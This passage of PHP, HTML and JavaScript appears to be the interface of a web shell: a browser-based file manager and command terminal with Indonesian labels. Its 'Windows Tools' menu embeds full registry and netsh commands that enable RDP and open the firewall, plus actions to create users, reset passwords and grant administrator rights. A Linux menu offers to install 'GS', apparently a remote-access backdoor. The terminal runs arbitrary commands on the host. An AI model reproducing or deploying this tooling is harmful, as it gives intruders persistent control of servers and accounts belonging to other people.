#ace-editor-container { width: 100%; height: 450px; }
.ace_editor { font-family: 'Courier New', 'Fira Code', monospace; }
.editor-fullscreen { position: fixed !important; top: 0 !important; left: 0 !important; right: 0 !important; bottom: 0 !important; width: 100% !important; height: 100% !important; z-index: 99999 !important; background: #0f172a !important; margin: 0 !important; padding: 0 !important; border-radius: 0 !important; }
.editor-fullscreen #ace-editor-container { height: calc(100vh - 120px) !important; }
.modal-fullscreen .glass { max-width: 100% !important; width: 100% !important; height: 100% !important; max-height: 100% !important; border-radius: 0 !important; margin: 0 !important; }
.demo-badge { position: fixed; top: 10px; right: 10px; background: linear-gradient(135deg, #ef4444, #dc2626); color: white; padding: 6px 14px; border-radius: 20px; font-size: 12px; font-weight: bold; z-index: 10000; box-shadow: 0 4px 15px rgba(239, 68, 68, 0.4); animation: pulse-red 2s infinite; display: flex; align-items: center; gap: 8px; }
@keyframes pulse-red { 0% { box-shadow: 0 0 0 0 rgba(239, 68, 68, 0.7); } 70% { box-shadow: 0 0 0 10px rgba(239, 68, 68, 0); } 100% { box-shadow: 0 0 0 0 rgba(239, 68, 68, 0); } }
.skeleton-row { animation: fadeInOut 1.5s ease-in-out infinite; }
@keyframes fadeInOut { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }

/* FULLSCREEN TERMINAL */
.terminal-fullscreen {
    position: fixed !important;
    top: 0 !important;
    left: 0 !important;
    right: 0 !important;
    bottom: 0 !important;
    z-index: 99999 !important;
    background: #0f172a !important;
    padding: 20px !important;
    border-radius: 0 !important;
    border-top: none !important;
}
.terminal-fullscreen .border-t { border-top: none !important; }
.terminal-fullscreen #terminal-content {
    height: calc(100vh - 80px) !important;
    display: flex !important;
    flex-direction: column !important;
}
.terminal-fullscreen #terminal-output {
    flex: 1 !important;
    max-height: none !important;
    min-height: 200px !important;
    font-size: 16px !important;
    padding: 15px !important;
}
.terminal-fullscreen #command-input { font-size: 16px !important; padding: 12px !important; }
.terminal-fullscreen .terminal-indicator { width: 12px !important; height: 12px !important; }
.terminal-fullscreen #terminal-prompt { font-size: 16px !important; }

/* DRAG & DROP */
.drop-zone {
    position: relative;
    transition: all 0.3s ease;
}
.drop-zone.drag-over {
    border: 3px dashed #3b82f6 !important;
    background: rgba(59, 130, 246, 0.08) !important;
}
.drop-zone .drop-message {
    display: none;
    position: absolute;
    top: 50%;
    left: 50%;
    transform: translate(-50%, -50%);
    background: rgba(15, 23, 42, 0.95);
    padding: 40px 50px;
    border-radius: 16px;
    border: 3px dashed #3b82f6;
    color: #3b82f6;
    font-size: 22px;
    font-weight: bold;
    z-index: 100;
    text-align: center;
    pointer-events: none;
    box-shadow: 0 0 60px rgba(59, 130, 246, 0.2);
}
.drop-zone.drag-over .drop-message {
    display: block;
    animation: dropPulse 0.8s ease-in-out infinite alternate;
}
@keyframes dropPulse {
    from { transform: translate(-50%, -50%) scale(1); opacity: 0.8; }
    to { transform: translate(-50%, -50%) scale(1.03); opacity: 1; }
}
.drop-zone .drop-message i { font-size: 50px; display: block; margin-bottom: 15px; color: #60a5fa; }
.drop-zone .drop-message .sub { font-size: 14px; color: #94a3b8; font-weight: normal; margin-top: 5px; }

/* SHELL LOCK/UNLOCK */
.file-shell-locked {
    opacity: 0.9;
    border-left: 3px solid #ef4444;
}
.file-shell-locked .permission-bits {
    color: #ef4444;
    background: rgba(239, 68, 68, 0.1);
}

.folder-shell-locked {
    opacity: 0.9;
    border-left: 3px solid #f59e0b;
}
.folder-shell-locked .permission-bits {
    color: #f59e0b;
    background: rgba(245, 158, 11, 0.1);
}

.shell-lock-icon { color: #f97316; }
.shell-unlock-icon { color: #ef4444; }
.shell-lock-icon:hover { color: #ea580c; }
.shell-unlock-icon:hover { color: #dc2626; }

/* RESPONSIVE */
@media (max-width: 768px) {
    .btn { padding: 0.25rem 0.75rem; font-size: 12px; }
    table { font-size: 13px; }
    th, td { padding: 8px !important; }
    th:nth-child(4), td:nth-child(4) { display: none; }
    #folder-name, #file-name { width: 100px; font-size: 12px; }
    .toast { font-size: 12px; }
}
@media (max-width: 640px) {
    body { font-size: 12px; }
    h1 { font-size: 18px !important; }
    thead th:nth-child(4), tbody td:nth-child(4) { display: none; }
    thead th:nth-child(5), tbody td:nth-child(5) { display: none; }
    .flex.flex-wrap { gap: 6px; }
    .flex.flex-wrap .btn, .flex.flex-wrap button, .flex.flex-wrap label { padding: 6px 10px; font-size: 11px; }
    #folder-name, #file-name { width: 80px; }
    .ml-auto { margin-left: 0; }
    .flex.items-center.gap-2 { flex-wrap: wrap; justify-content: flex-start; width: 100%; margin-top: 8px; }
    .terminal { font-size: 11px; }
    #terminal-prompt { font-size: 10px; max-width: 80px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
    #command-input { font-size: 11px; }
    #terminal-output { max-height: 150px; font-size: 10px; }
    .dropdown-content { position: fixed; top: auto; bottom: 0; left: 0; right: 0; width: 100%; max-width: 100%; border-radius: 20px 20px 0 0; max-height: 60vh; }
    .dropdown-item { padding: 12px 16px; font-size: 14px; }
    #toasts { top: 60px; right: 10px; width: calc(100% - 20px); max-width: 350px; }
    .drop-zone .drop-message { padding: 20px 25px; font-size: 16px; }
    .drop-zone .drop-message i { font-size: 30px; }
}
@media (max-width: 480px) {
    .flex.flex-wrap.gap-2 { flex-direction: column; align-items: stretch; }
    .flex.flex-wrap.gap-2 > div { width: 100%; }
    .flex.gap-1 { justify-content: space-between; }
    .btn span:not(.hidden), button span:not(.hidden) { display: none; }
    .btn i, button i { margin-right: 0; font-size: 14px; }
    .btn { padding: 8px 12px; justify-content: center; }
    .actions-cell .flex { flex-wrap: wrap; gap: 4px; }
    .actions-cell button { padding: 4px; }
    .actions-cell button i { font-size: 12px; }
}
</style>
</head>
<div id="toasts" class="fixed top-4 right-4 z-50 space-y-2 w-80"></div>
<body class="flex flex-col h-screen">
    <?php if ($demo_mode): ?>
    <div class="demo-badge" style="position: fixed; top: 10px; right: 10px; background: linear-gradient(135deg, #ef4444, #dc2626); color: white; padding: 6px 14px; border-radius: 20px; font-size: 12px; font-weight: bold; z-index: 10000; box-shadow: 0 4px 15px rgba(239,68,68,0.4); display: flex; align-items: center; gap: 8px;">
        <i class="fas fa-eye"></i> DEMO MODE
    </div>
    <?php endif; ?>
    <div class="flex-1 flex flex-col overflow-hidden">
        <header class="glass backdrop-blur-md bg-gray-900/80 border-b border-gray-700/50 rounded-b-2xl shadow-2xl sticky top-0 z-50">
            <div class="p-4 lg:p-5">
                <div class="flex flex-col lg:flex-row lg:justify-between lg:items-center gap-4 mb-5">
                    <div class="space-y-2">
                        <div class="flex items-center gap-3 flex-wrap">
                            <div class="flex items-center gap-2">
                                <div class="w-10 h-10 rounded-xl bg-gradient-to-br from-blue-500/20 to-purple-500/20 flex items-center justify-center backdrop-blur-sm border border-white/10">
                                    <i class="fas fa-server text-blue-400 text-xl"></i>
                                </div>
                                <h1 class="text-2xl lg:text-3xl font-extrabold bg-gradient-to-r from-blue-400 via-cyan-400 to-purple-500 bg-clip-text text-transparent animate-gradient">
                                    <?php echo $isWindows ? 'Windows Mode' : 'Linux Mode'; ?>
                                </h1>
                                <div id="disk-info" class="inline-flex items-center gap-2 px-3 py-1.5 bg-gray-800/50 rounded-lg border border-gray-700/50 backdrop-blur-sm">
                                    <div class="w-2 h-2 bg-green-400 rounded-full animate-pulse"></div>
                                    <i class="fas fa-hdd text-gray-400 text-sm"></i>
                                    <span class="text-xs text-gray-300 font-mono">Loading storage info...</span>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div class="flex items-center gap-2">
                        <button onclick="logout()" class="group relative px-4 py-2.5 bg-gradient-to-r from-red-600 to-pink-600 hover:from-red-700 hover:to-pink-700 rounded-xl text-white font-semibold shadow-lg shadow-red-500/30 transition-all duration-300 transform hover:scale-105 active:scale-95 overflow-hidden">
                            <span class="absolute inset-0 bg-white/30 transform -skew-x-12 -translate-x-full group-hover:translate-x-full transition-transform duration-700"></span>
                            <div class="relative z-10 flex items-center gap-2">
                                <i class="fas fa-sign-out-alt group-hover:animate-pulse"></i>
                                <span class="hidden sm:inline tracking-wider">LOGOUT</span>
                            </div>
                            <span class="absolute -top-1 -right-1 w-3 h-3 bg-red-400 rounded-full animate-ping opacity-75"></span>
                            <span class="absolute -top-1 -right-1 w-3 h-3 bg-red-500 rounded-full"></span>
                        </button>
                        <button onclick="loadDir(currentDir)" class="px-4 py-2.5 bg-gray-700 hover:bg-gray-600 rounded-xl text-white transition-all duration-200 flex items-center gap-2 border border-gray-600 hover:border-gray-500">
                            <i class="fas fa-sync-alt text-sm group-hover:rotate-180 transition-transform duration-500"></i>
                            <span class="hidden sm:inline">Refresh</span>
                        </button>
                    </div>
                </div>
                <div class="mb-4 group">
                    <div class="flex items-center gap-2 bg-gray-800/40 backdrop-blur-sm p-2.5 rounded-xl border border-gray-700/50 hover:border-gray-600/50 transition-all duration-200">
                        <div class="flex items-center gap-1.5 px-2 py-1 bg-gradient-to-r from-blue-500/20 to-purple-500/20 rounded-lg border border-blue-500/30">
                            <i class="fas fa-folder-open text-blue-400 text-xs"></i>
                            <span class="text-xs font-mono font-semibold text-blue-400">FM</span>
                        </div>
                        <div class="w-px h-5 bg-gray-600"></div>
                        <div id="breadcrumbs" class="flex items-center flex-wrap gap-1.5 text-sm flex-1 font-mono">
                            <?php echo buildBreadcrumbs($_SESSION['fm_current_dir'], $isWindows); ?>
                        </div>
                        <button onclick="syncFMtoTerminal()" class="ml-2 px-3 py-1.5 bg-gradient-to-r from-green-600 to-emerald-600 hover:from-green-700 hover:to-emerald-700 rounded-lg text-white text-xs font-medium transition-all duration-200 flex items-center gap-1.5 shadow-lg shadow-green-500/20" title="Sync FM Directory ke Terminal">
                            <i class="fas fa-arrow-right"></i>
                            <i class="fas fa-terminal text-xs"></i>
                            <span class="hidden sm:inline">Sync ke Terminal</span>
                        </button>
                    </div>
                </div>
                <div class="flex flex-wrap gap-2 items-center">
                    <div class="flex flex-wrap gap-2">
                        <label for="file-upload" class="px-4 py-2 bg-gradient-to-r from-blue-600 to-blue-700 hover:from-blue-700 hover:to-blue-800 rounded-lg text-white text-sm font-medium cursor-pointer transition-all duration-200 flex items-center gap-2 shadow-lg shadow-blue-500/20">
                            <i class="fas fa-upload"></i>
                            <span>Upload</span>
                        </label>
                        <input type="file" id="file-upload" multiple class="hidden">
                        <div class="flex gap-1 bg-gray-800/50 rounded-lg p-1 border border-gray-700">
                            <input type="text" id="folder-name" placeholder="Folder name" class="px-3 py-1.5 bg-gray-900 border border-gray-700 rounded-lg text-sm w-36 focus:outline-none focus:border-blue-500 transition-colors">
                            <button onclick="createFolder()" class="px-3 py-1.5 bg-green-600 hover:bg-green-700 rounded-lg text-white text-sm transition-all duration-200 flex items-center gap-1">
                                <i class="fas fa-folder-plus"></i>
                                <span class="hidden sm:inline">New</span>
                            </button>
                        </div>
                        <div class="flex gap-1 bg-gray-800/50 rounded-lg p-1 border border-gray-700">
                            <input type="text" id="file-name" placeholder="File name" class="px-3 py-1.5 bg-gray-900 border border-gray-700 rounded-lg text-sm w-36 focus:outline-none focus:border-blue-500 transition-colors">
                            <button onclick="createFile()" class="px-3 py-1.5 bg-green-600 hover:bg-green-700 rounded-lg text-white text-sm transition-all duration-200 flex items-center gap-1">
                                <i class="fas fa-file-plus"></i>
                                <span class="hidden sm:inline">New</span>
                            </button>
                        </div>
                    </div>
                    <div class="flex gap-1 bg-gray-800/50 rounded-lg p-1 border border-gray-700">
                        <button onclick="moveSelected()" class="px-3 py-1.5 bg-yellow-600 hover:bg-yellow-700 rounded-lg text-white text-sm transition-all duration-200 flex items-center gap-1" title="Move selected items to another directory">
                            <i class="fas fa-cut"></i>
                            <span class="hidden sm:inline">Move</span>
                        </button>
                        <button onclick="copySelected()" class="px-3 py-1.5 bg-blue-600 hover:bg-blue-700 rounded-lg text-white text-sm transition-all duration-200 flex items-center gap-1" title="Copy selected items to another directory">
                            <i class="fas fa-copy"></i>
                            <span class="hidden sm:inline">Copy</span>
                        </button>
                    </div>
                    <div class="dropdown relative windows-only">
                        <button onclick="toggleWindowsTools()" class="px-4 py-2 bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 rounded-lg text-white text-sm font-medium transition-all duration-200 flex items-center gap-2 shadow-lg shadow-purple-500/20">
                            <i class="fab fa-windows"></i>
                            <span>Windows Tools</span>
                            <i class="fas fa-chevron-down text-xs transition-transform duration-200" id="dropdown-arrow-windows"></i>
                        </button>
                        <div id="windows-tools-dropdown" class="dropdown-content hidden">
                            <div class="p-2 border-b border-gray-700 bg-gray-900/50">
                                <span class="text-xs text-gray-400"><i class="fab fa-windows mr-1"></i> Windows Administrative Tools</span>
                            </div>
                            <div class="dropdown-item" onclick="runWindowsCommand('Aktifkan RDP', 'reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f && netsh advfirewall firewall set rule group=\"remote desktop\" new enable=Yes && echo RDP telah diaktifkan')">
                                <i class="fas fa-desktop text-blue-400 w-5"></i>
                                <span class="flex-1">🔓 Aktifkan RDP</span>
                            </div>
                            <div class="dropdown-item" onclick="runWindowsCommand('Nonaktifkan RDP', 'reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 1 /f && echo RDP telah dinonaktifkan')">
                                <i class="fas fa-desktop text-red-400 w-5"></i>
                                <span class="flex-1">🔒 Nonaktifkan RDP</span>
                            </div>
                            <div class="dropdown-item" onclick="runWindowsCommand('Cek Status RDP', 'reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections')">
                                <i class="fas fa-info-circle text-blue-400 w-5"></i>
                                <span class="flex-1">ℹ️ Cek Status RDP</span>
                            </div>
                            <div class="dropdown-item" onclick="runWindowsCommand('Cek Port RDP', 'reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp\" /v PortNumber')">
                                <i class="fas fa-plug text-orange-400 w-5"></i>
                                <span class="flex-1">🔌 Cek Port RDP</span>
                            </div>
                            <div class="dropdown-divider"></div>
                            <div class="dropdown-item" onclick="showCreateUserModal()">
                                <i class="fas fa-user-plus text-green-400 w-5"></i>
                                <span class="flex-1">👤 Buat User Baru</span>
                            </div>
                            <div class="dropdown-item" onclick="showResetPasswordModal()">
                                <i class="fas fa-key text-yellow-400 w-5"></i>
                                <span class="flex-1">🔐 Reset Password User</span>
                            </div>
                            <div class="dropdown-item" onclick="showAddAdminModal()">
                                <i class="fas fa-user-shield text-purple-400 w-5"></i>
                                <span class="flex-1">👑 Jadikan User Sebagai Admin</span>
                            </div>
                            <div class="dropdown-divider"></div>
                            <div class="dropdown-item" onclick="runWindowsCommand('List Semua User', 'net user')">
                                <i class="fas fa-users text-blue-400 w-5"></i>
                                <span class="flex-1">📋 List Semua User</span>
                            </div>
                            <div class="dropdown-item" onclick="runWindowsCommand('List User RDP', 'net localgroup \"Remote Desktop Users\"')">
                                <i class="fas fa-users text-green-400 w-5"></i>
                                <span class="flex-1">📋 User yang Bisa RDP</span>
                            </div>
                            <div class="dropdown-item" onclick="runWindowsCommand('List Admin Group', 'net localgroup Administrators')">
                                <i class="fas fa-shield-alt text-purple-400 w-5"></i>
                                <span class="flex-1">📋 User Administrator</span>
                            </div>
                        </div>
                    </div>
                    <div class="dropdown relative linux-only">
                        <button onclick="toggleLinuxTools()" class="px-4 py-2 bg-gradient-to-r from-green-600 to-teal-600 hover:from-green-700 hover:to-teal-700 rounded-lg text-white text-sm font-medium transition-all duration-200 flex items-center gap-2 shadow-lg shadow-green-500/20">
                            <i class="fab fa-linux"></i>
                            <span>Linux Tools</span>
                            <i class="fas fa-chevron-down text-xs transition-transform duration-200" id="dropdown-arrow-linux"></i>
                        </button>
                        <div id="linux-tools-dropdown" class="dropdown-content hidden">
                            <div class="p-2 border-b border-gray-700 bg-gray-900/50">
                                <span class="text-xs text-gray-400"><i class="fab fa-linux mr-1"></i> Linux Administrative Tools</span>
                            </div>
                            <div class="dropdown-item" onclick="installgs()">
                                <i class="fas fa-cogs text-orange-400 w-5"></i>
                                <span class="flex-1">📦 Install GS</span>
                            </div>
                            <div class="dropdown-item" onclick="uninstallgs()">
                                <i class="fas fa-trash-alt text-red-400 w-5"></i>
                                <span class="flex-1">🗑️ Uninstall GS</span>
                            </div>
                        </div>
                    </div>
                    <div class="flex items-center gap-2 ml-auto">
                        <div class="px-3 py-1.5 bg-gray-800/50 rounded-lg border border-gray-700">
                            <span id="selected-count" class="text-sm font-mono text-cyan-400">0 selected</span>
                        </div>
                        <div class="flex gap-1 bg-gray-800/50 rounded-lg p-1 border border-gray-700">
                            <button onclick="selectAll()" class="px-3 py-1.5 bg-gray-700 hover:bg-gray-600 rounded-lg text-xs text-white transition-colors">
                                <i class="fas fa-check-double"></i>
                                <span class="hidden md:inline ml-1">All</span>
                            </button>
                            <button onclick="clearSelection()" class="px-3 py-1.5 bg-gray-700 hover:bg-gray-600 rounded-lg text-xs text-white transition-colors">
                                <i class="fas fa-times"></i>
                                <span class="hidden md:inline ml-1">Clear</span>
                            </button>
                            <button onclick="zipSelected()" class="px-3 py-1.5 bg-yellow-600 hover:bg-yellow-700 rounded-lg text-xs text-white transition-colors">
                                <i class="fas fa-file-archive"></i>
                                <span class="hidden md:inline ml-1">Zip</span>
                            </button>
                            <button onclick="deleteSelected()" class="px-3 py-1.5 bg-red-600 hover:bg-red-700 rounded-lg text-xs text-white transition-colors">
                                <i class="fas fa-trash"></i>
                                <span class="hidden md:inline ml-1">Del</span>
                            </button>
                        </div>
                    </div>
                </div>
            </div>
        </header>
        <!-- File Table with Drop Zone -->
        <div class="flex-1 overflow-auto scroll-custom drop-zone" id="drop-zone">
            <div class="drop-message">
                <i class="fas fa-cloud-upload-alt"></i>
                📤 Drop files here to upload
                <div class="sub">Supports all file types up to 100MB</div>
            </div>
            <table class="w-full">
                <thead class="sticky top-0 bg-gray-900/95 z-10">
                    <tr class="border-b border-gray-800">
                        <th class="p-3 w-12 text-center">
                            <input type="checkbox" id="select-all" class="rounded" onchange="toggleSelectAll(this.checked)">
                        </th>
                        <th class="p-3 text-left text-sm font-medium text-gray-300">Name</th>
                        <th class="p-3 text-left text-sm font-medium text-gray-300 w-32">Size</th>
                        <th class="p-3 text-left text-sm font-medium text-gray-300 w-32">Permissions</th>
                        <th class="p-3 text-left text-sm font-medium text-gray-300 w-32">Owner/Group</th>
                        <th class="p-3 text-left text-sm font-medium text-gray-300 w-48">Modified</th>
                        <th class="p-3 text-left text-sm font-medium text-gray-300 w-80">Actions</th>
                    </tr>
                </thead>
                <tbody id="file-table" class="divide-y divide-gray-800"></tbody>
            </table>
            <div id="empty-state" class="hidden text-center py-12">
                <i class="fas fa-folder-open text-4xl text-gray-600 mb-4"></i>
                <p class="text-gray-400">This directory is empty</p>
            </div>
            <div id="loading" class="hidden">
                <div class="space-y-2 p-3">
                    <div class="skeleton-row flex items-center gap-3 p-3">
                        <div class="skeleton-checkbox w-5 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-icon w-8 h-8 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-name flex-1 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-size w-20 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-perms w-24 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-date w-32 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-actions w-40 h-5 bg-gray-700 rounded animate-pulse"></div>
                    </div>
                    <div class="skeleton-row flex items-center gap-3 p-3">
                        <div class="skeleton-checkbox w-5 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-icon w-8 h-8 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-name flex-1 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-size w-20 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-perms w-24 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-date w-32 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-actions w-40 h-5 bg-gray-700 rounded animate-pulse"></div>
                    </div>
                    <div class="skeleton-row flex items-center gap-3 p-3">
                        <div class="skeleton-checkbox w-5 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-icon w-8 h-8 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-name flex-1 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-size w-20 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-perms w-24 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-date w-32 h-5 bg-gray-700 rounded animate-pulse"></div>
                        <div class="skeleton-actions w-40 h-5 bg-gray-700 rounded animate-pulse"></div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Terminal -->
    <div class="border-t border-gray-800 bg-gray-900" id="terminal-wrapper">
        <div class="flex items-center justify-between p-2 border-b border-gray-800">
            <div class="flex items-center gap-2">
                <i class="fas fa-terminal text-green-400"></i>
                <span class="text-sm font-medium">Terminal</span>
                <span id="exec-method" class="text-xs px-2 py-1 bg-gray-800 rounded">Testing...</span>
                <span id="current-dir-terminal" class="text-xs text-gray-400 truncate max-w-xs"></span>
                <span id="sync-indicator" class="hidden text-xs px-2 py-0.5 bg-green-900/50 text-green-400 rounded-full">
                    <i class="fas fa-check-circle mr-1"></i> Synced
                </span>
            </div>
            <div class="flex items-center gap-2">
                <button onclick="syncTerminalToFM()" class="text-xs text-blue-400 hover:text-blue-300 flex items-center gap-1" title="Sync Terminal ke FM">
                    <i class="fas fa-arrow-left"></i>
                    <span class="hidden sm:inline">Terminal → FM</span>
                </button>
                <button onclick="syncFMtoTerminal()" class="text-xs text-green-400 hover:text-green-300 flex items-center gap-1" title="Sync FM ke Terminal">
                    <span class="hidden sm:inline">FM →</span>
                    <i class="fas fa-arrow-right"></i>
                    <i class="fas fa-terminal text-xs"></i>
                </button>
                <div class="w-px h-5 bg-gray-700"></div>
                <button onclick="clearTerminal()" class="text-xs text-gray-400 hover:text-white">
                    <i class="fas fa-trash"></i> Clear
                </button>
                <button onclick="toggleTerminalFullscreen()" id="terminal-fullscreen-btn" class="text-xs text-gray-400 hover:text-white" title="Fullscreen (F11)">
                    <i class="fas fa-expand"></i>
                </button>
            </div>
        </div>
        <div id="terminal-content" class="p-3 bg-black">
            <div id="terminal-output" class="terminal mb-3 max-h-64 overflow-y-auto scroll-custom space-y-1"></div>
            <form onsubmit="executeCommand(event)" class="flex items-stretch gap-2">
                <div class="flex-1 flex items-stretch bg-gray-900 rounded border border-gray-700 overflow-hidden">
                    <div class="px-3 py-2 text-green-400 flex items-center">
                        <span class="terminal-indicator mr-1"></span>
                        <span id="terminal-prompt"><?php
                            $promptDir = $_SESSION['terminal_current_dir'];
                            if ($isWindows) {
                                $promptDir = str_replace('\\', '/', $promptDir);
                                echo htmlspecialchars($promptDir) . '>';
                            } else {
                                echo htmlspecialchars(basename($promptDir) ?: '/') . '$';
                            }
                        ?></span>
                    </div>
                    <input type="text" id="command-input" class="flex-1 px-2 py-2 bg-transparent border-none outline-none text-sm terminal" placeholder="<?php echo $isWindows ? 'Enter command (dir, cd, type)' : 'Enter command (cd, ls, pwd)'; ?>" autocomplete="off" autofocus>
                </div>
                <button type="submit" class="btn btn-primary">
                    <i class="fas fa-play"></i>
                </button>
            </form>
        </div>
    </div>

    <!-- Modal -->
    <div id="modal" class="hidden fixed inset-0 z-50 flex items-center justify-center bg-black bg-opacity-75 p-4">
        <div class="glass rounded-lg shadow-2xl w-full max-w-6xl max-h-[90vh] flex flex-col">
            <div class="flex justify-between items-center p-4 border-b border-gray-800">
                <h3 id="modal-title" class="text-lg font-medium"></h3>
                <button onclick="closeModal()" class="text-2xl text-gray-400 hover:text-white">&times;</button>
            </div>
            <div id="modal-body" class="flex-1 overflow-auto p-4"></div>
        </div>
    </div>

    <!-- Directory Picker Modal -->
    <div id="dir-picker-modal" class="hidden fixed inset-0 z-50 flex items-center justify-center bg-black bg-opacity-75 p-4">
        <div class="glass rounded-lg shadow-2xl w-full max-w-lg">
            <div class="flex justify-between items-center p-4 border-b border-gray-800">
                <h3 id="dir-picker-title" class="text-lg font-medium">Select Destination</h3>
                <button onclick="closeDirPickerModal()" class="text-2xl text-gray-400 hover:text-white">&times;</button>
            </div>
            <div class="p-4">
                <div class="mb-4">
                    <label class="block text-sm text-gray-400 mb-2">Destination Directory</label>
                    <div class="flex gap-2">
                        <input type="text" id="dest-directory" class="flex-1 px-3 py-2 bg-gray-800 border border-gray-700 rounded-lg text-sm focus:outline-none focus:border-blue-500" value="<?php echo addslashes($_SESSION['fm_current_dir']); ?>">
                        <button onclick="browseDestDirectory()" class="px-3 py-2 bg-gray-700 hover:bg-gray-600 rounded-lg text-sm">
                            <i class="fas fa-folder-open"></i> Browse
                        </button>
                    </div>
                </div>
                <div id="dest-browser" class="hidden mb-4">
                    <div class="mb-2 flex items-center gap-2">
                        <button onclick="goUpDestDir()" class="px-2 py-1 bg-gray-700 rounded text-sm">
                            <i class="fas fa-arrow-up"></i> Up
                        </button>
                        <div id="dest-breadcrumbs" class="flex-1 text-xs text-gray-400 font-mono truncate"></div>
                    </div>
                    <div id="dest-files-list" class="max-h-64 overflow-y-auto border border-gray-700 rounded-lg bg-gray-900/50"></div>
                </div>
                <div class="flex gap-2 mt-4">
                    <button onclick="confirmDirPicker()" class="flex-1 btn btn-primary">
                        <i class="fas fa-check"></i> Confirm
                    </button>
                    <button onclick="closeDirPickerModal()" class="flex-1 btn btn-secondary">Cancel</button>
                </div>
            </div>
        </div>
    </div>

    <script>
// ============================================
// VARIABLES
// ============================================
let currentDir = '<?php echo addslashes($_SESSION["fm_current_dir"]); ?>';
let terminalDir = '<?php echo addslashes($_SESSION["terminal_current_dir"] ?? $_SESSION["fm_current_dir"]); ?>';
let selectedFiles = new Set();
let isWindows = <?php echo $isWindows ? 'true' : 'false'; ?>;
let dirPickerCallback = null;
let currentDestDir = currentDir;
let destBrowserDir = currentDir;
let terminalFullscreen = false;

// ============================================
// TOAST NOTIFICATION
// ============================================
function showToast(message, type = 'info', allowHtml = false) {
    const toast = document.createElement('div');
    toast.className = `toast p-4 rounded-lg border-l-4 ${type === 'success' ? 'bg-green-900 border-green-700' : type === 'error' ? 'bg-red-900 border-red-700' : type === 'warning' ? 'bg-yellow-900 border-yellow-700' : 'bg-blue-900 border-blue-700'} shadow-lg`;
    if (allowHtml) {
        toast.innerHTML = `
            <div class="flex items-start gap-3">
                <i class="fas fa-${type === 'success' ? 'check-circle' : type === 'error' ? 'times-circle' : type === 'warning' ? 'exclamation-triangle' : 'info-circle'} mt-0.5"></i>
                <div class="flex-1">
                    <div>${message}</div>
                    <div class="text-sm opacity-80 mt-1">${new Date().toLocaleTimeString()}</div>
                </div>
                <button onclick="this.parentElement.parentElement.remove()" class="text-gray-400 hover:text-white">
                    <i class="fas fa-times"></i>
                </button>
            </div>
        `;
    } else {
        toast.innerHTML = `
            <div class="flex items-start gap-3">
                <i class="fas fa-${type === 'success' ? 'check-circle' : type === 'error' ? 'times-circle' : type === 'warning' ? 'exclamation-triangle' : 'info-circle'} mt-0.5"></i>
                <div class="flex-1">
                    <div class="font-medium">${message}</div>
                    <div class="text-sm opacity-80 mt-1">${new Date().toLocaleTimeString()}</div>
                </div>
                <button onclick="this.parentElement.parentElement.remove()" class="text-gray-400 hover:text-white">
                    <i class="fas fa-times"></i>
                </button>
            </div>
        `;
    }
    document.getElementById('toasts').appendChild(toast);
    setTimeout(() => {
        if (toast.parentElement) toast.remove();
    }, 5000);
    return toast;
}

// ============================================
// TERMINAL FUNCTIONS
// ============================================
function updateTerminalPrompt() {
    const promptEl = document.getElementById('terminal-prompt');
    if (isWindows) {
        promptEl.textContent = terminalDir.replace(/\\/g, '/') + '>';
    } else {
        promptEl.textContent = (terminalDir.split('/').pop() || '/') + '$';
    }
    document.getElementById('current-dir-terminal').textContent = terminalDir;
    checkSyncStatus();
}

function checkSyncStatus() {
    const indicator = document.getElementById('sync-indicator');
    if (!indicator) return;
    if (currentDir === terminalDir) {
        indicator.classList.remove('hidden');
        indicator.innerHTML = '<i class="fas fa-check-circle mr-1"></i> Synced';
        indicator.className = 'text-xs px-2 py-0.5 bg-green-900/50 text-green-400 rounded-full';
    } else {
        indicator.classList.add('hidden');
    }
}

function toggleTerminalFullscreen() {
    const terminal = document.getElementById('terminal-wrapper');
    const btn = document.getElementById('terminal-fullscreen-btn');
    if (!terminalFullscreen) {
        terminal.classList.add('terminal-fullscreen');
        btn.innerHTML = '<i class="fas fa-compress"></i>';
        terminalFullscreen = true;
        setTimeout(() => {
            document.getElementById('command-input').focus();
            const output = document.getElementById('terminal-output');
            if (output) output.scrollTop = output.scrollHeight;
        }, 100);
    } else {
        terminal.classList.remove('terminal-fullscreen');
        btn.innerHTML = '<i class="fas fa-expand"></i>';
        terminalFullscreen = false;
        setTimeout(() => {
            const output = document.getElementById('terminal-output');
            if (output) output.scrollTop = output.scrollHeight;
        }, 200);
    }
}

document.addEventListener('keydown', function(e) {
    if (e.key === 'Escape' && terminalFullscreen) {
        toggleTerminalFullscreen();
    }
});

function syncFMtoTerminal() {
    const fmDir = currentDir;
    if (!fmDir) {
        showToast('FM directory not available', 'error');
        return;
    }
    fetch(`?action=sync_terminal_dir&dir=${encodeURIComponent(fmDir)}`)
        .then(res => res.json())
        .then(data => {
            if (data.success) {
